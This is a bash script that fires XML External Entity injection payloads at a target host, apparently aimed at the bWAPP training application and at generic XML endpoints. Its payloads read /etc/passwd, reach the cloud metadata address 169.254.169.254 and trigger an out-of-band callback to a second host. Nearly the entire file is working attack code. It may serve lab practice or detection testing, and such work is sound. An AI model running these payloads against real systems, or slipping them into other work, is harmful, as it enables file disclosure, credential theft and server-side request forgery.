#!/usr/bin/env bash
# XXE (XML External Entity) injection attacks
TARGET="${1:-192.0.2.141}"

XXE_BASIC='<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>'
XXE_SSRF='<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><root>&xxe;</root>'
XXE_BLIND='<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://192.0.2.101:8080/xxe-probe">%xxe;]><root>test</root>'
XXE_OOB='<?xml version="1.0"?><!DOCTYPE test [<!ENTITY % init SYSTEM "data://text/plain;base64,ZmlsZTovLy9ldGMvcGFzc3dk">%init;]><root/>'

PAYLOADS=("$XXE_BASIC" "$XXE_SSRF" "$XXE_BLIND" "$XXE_OOB")

echo "[XXE] XXE injection → $TARGET"

# bWAPP XML injection endpoint
for payload in "${PAYLOADS[@]}"; do
    for i in $(seq 1 3); do
        curl -sf -X POST \
             -H "Content-Type: application/xml" \
             --connect-timeout 3 --max-time 5 \
             "http://${TARGET}:8082/bWAPP/xxe-1.php" \
             -d "$payload" -o /dev/null 2>/dev/null || true
        curl -sf -X POST \
             -H "Content-Type: text/xml" \
             --connect-timeout 3 --max-time 5 \
             "http://${TARGET}:8082/bWAPP/xxe-2.php" \
             -d "$payload" -o /dev/null 2>/dev/null || true
    done
done

# Generic XML endpoint probing
for port in 8081 8082 8083; do
    for payload in "${PAYLOADS[@]}"; do
        curl -sf -X POST \
             -H "Content-Type: application/xml" \
             --connect-timeout 3 --max-time 5 \
             "http://${TARGET}:${port}/xml" \
             -d "$payload" -o /dev/null 2>/dev/null || true
        curl -sf -X POST \
             -H "Content-Type: application/xml" \
             --connect-timeout 3 --max-time 5 \
             "http://${TARGET}:${port}/api/xml" \
             -d "$payload" -o /dev/null 2>/dev/null || true
    done
done

echo "[XXE] Done"
